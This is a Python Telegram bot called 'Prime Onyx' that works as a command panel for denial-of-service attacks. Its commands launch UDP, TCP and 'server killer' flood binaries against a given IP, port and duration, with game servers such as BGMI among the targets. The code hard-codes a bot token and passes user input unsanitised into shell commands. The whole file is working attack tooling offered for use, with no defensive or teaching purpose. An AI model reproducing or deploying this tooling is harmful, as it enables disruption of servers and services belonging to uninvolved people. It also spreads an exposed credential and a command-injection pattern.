#!/usr/bin/env python3
import telebot
import subprocess
import os
import time
import threading

# ============================================
# CONFIGURATION
# ============================================
TOKEN = '8288473926:AAFvSnO1GnTEgko0J-SWrqF4hLcVvxGBDPk'
ADMIN_ID = 6550485678

bot = telebot.TeleBot(TOKEN)

# Attack tracking
active_attacks = {}

# ============================================
# COMMANDS
# ============================================

@bot.message_handler(commands=['start'])
def start_cmd(message):
    bot.reply_to(message, """🔥 *PRIME ONYX BOT* 🔥

*Commands:*
/attack IP PORT TIME - UDP Flood
/bgmi IP PORT TIME - BGMI Game Attack
/killer IP PORT TIME - Server Crash (1500 threads)
/multi IP PORT TIME - Multi Attack (UDP+TCP)
/status - Bot Status
/help - Help Menu

*Example:* `/attack 8.8.8.8 80 30`

👑 *Owner:* @Prime_X_Army""", parse_mode='Markdown')

@bot.message_handler(commands=['help'])
def help_cmd(message):
    bot.reply_to(message, """📚 *PRIME ONYX HELP*

*Attack Commands:*
`/attack IP PORT TIME` - UDP Flood (500 threads)
`/bgmi IP PORT TIME` - BGMI Game Attack (1000 threads)
`/killer IP PORT TIME` - Server Crash (1500 threads)
`/multi IP PORT TIME` - Multi Attack (UDP+TCP)

*Parameters:*
IP - Target IP address
PORT - Target port (1-65535)
TIME - Duration in seconds (10-300)

*Examples:*
`/attack 8.8.8.8 80 30`
`/bgmi 34.4.24.64 26861 300`
`/killer 34.4.24.64 26861 300`

👑 *Owner:* @Prime_X_Army""", parse_mode='Markdown')

@bot.message_handler(commands=['status'])
def status_cmd(message):
    bot.reply_to(message, f"""✅ *Bot Online*

👑 Admin: {ADMIN_ID}
📊 Active Attacks: {len(active_attacks)}

*Available Binaries:*
🔹 BGMI Killer: {'✅' if os.path.exists('./bgmi_killer') else '❌'}
🔹 Multi Attack: {'✅' if os.path.exists('./multiattack') else '❌'}
🔹 UDP Attack: {'✅' if os.path.exists('./sysopt') else '❌'}

💡 Use /help for commands""", parse_mode='Markdown')

@bot.message_handler(commands=['attack'])
def attack_cmd(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "❌ Unauthorized!")
        return
    
    try:
        args = message.text.split()[1:]
        if len(args) != 3:
            bot.reply_to(message, "Usage: /attack IP PORT TIME (10-300 sec)")
            return
        
        ip, port, duration = args
        duration = int(duration)
        
        if duration < 10 or duration > 300:
            bot.reply_to(message, "Time must be 10-300 seconds")
            return
        
        # Use sysopt if exists, else use built-in
        if os.path.exists("./sysopt"):
            cmd = f"./sysopt {ip} {port} {duration} 500"
        else:
            cmd = f"./bgmi_killer {ip} {port} {duration} 500"
        
        bot.reply_to(message, f"🚀 UDP Attack started on {ip}:{port} for {duration}s")
        subprocess.Popen(cmd, shell=True)
        
    except Exception as e:
        bot.reply_to(message, f"Error: {e}")

@bot.message_handler(commands=['bgmi'])
def bgmi_cmd(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "❌ Unauthorized!")
        return
    
    try:
        args = message.text.split()[1:]
        if len(args) != 3:
            bot.reply_to(message, "Usage: /bgmi IP PORT TIME (10-300 sec)")
            return
        
        ip, port, duration = args
        duration = int(duration)
        
        if duration < 10 or duration > 300:
            bot.reply_to(message, "Time must be 10-300 seconds")
            return
        
        if os.path.exists("./bgmi_killer"):
            cmd = f"./bgmi_killer {ip} {port} {duration} 1000"
        else:
            cmd = f"./sysopt {ip} {port} {duration} 1000"
        
        bot.reply_to(message, f"🎮 BGMI Attack started on {ip}:{port} for {duration}s")
        subprocess.Popen(cmd, shell=True)
        
    except Exception as e:
        bot.reply_to(message, f"Error: {e}")

@bot.message_handler(commands=['killer'])
def killer_cmd(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "❌ Unauthorized!")
        return
    
    try:
        args = message.text.split()[1:]
        if len(args) != 3:
            bot.reply_to(message, "Usage: /killer IP PORT TIME (10-300 sec)")
            return
        
        ip, port, duration = args
        duration = int(duration)
        
        if duration < 10 or duration > 300:
            bot.reply_to(message, "Time must be 10-300 seconds")
            return
        
        if not os.path.exists("./bgmi_killer"):
            bot.reply_to(message, "❌ BGMI Killer binary not found! Compile first.")
            return
        
        cmd = f"./bgmi_killer {ip} {port} {duration} 1500"
        bot.reply_to(message, f"💀 SERVER KILLER started on {ip}:{port} for {duration}s")
        subprocess.Popen(cmd, shell=True)
        
    except Exception as e:
        bot.reply_to(message, f"Error: {e}")

@bot.message_handler(commands=['multi'])
def multi_cmd(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "❌ Unauthorized!")
        return
    
    try:
        args = message.text.split()[1:]
        if len(args) != 3:
            bot.reply_to(message, "Usage: /multi IP PORT TIME (10-300 sec)")
            return
        
        ip, port, duration = args
        duration = int(duration)
        
        if duration < 10 or duration > 300:
            bot.reply_to(message, "Time must be 10-300 seconds")
            return
        
        if not os.path.exists("./multiattack"):
            bot.reply_to(message, "❌ Multi Attack binary not found! Compile first.")
            return
        
        cmd = f"./multiattack {ip} {port} {duration} 800"
        bot.reply_to(message, f"⚡ MULTI ATTACK started on {ip}:{port} for {duration}s")
        subprocess.Popen(cmd, shell=True)
        
    except Exception as e:
        bot.reply_to(message, f"Error: {e}")

# ============================================
# MAIN
# ============================================
if __name__ == "__main__":
    print("=" * 50)
    print("🔥 PRIME ONYX TELEGRAM BOT")
    print("=" * 50)
    print(f"🤖 Bot Token: {TOKEN[:10]}...")
    print(f"👑 Admin ID: {ADMIN_ID}")
    print("=" * 50)
    print("✅ Bot is running...")
    
    while True:
        try:
            bot.infinity_polling(timeout=60)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(15)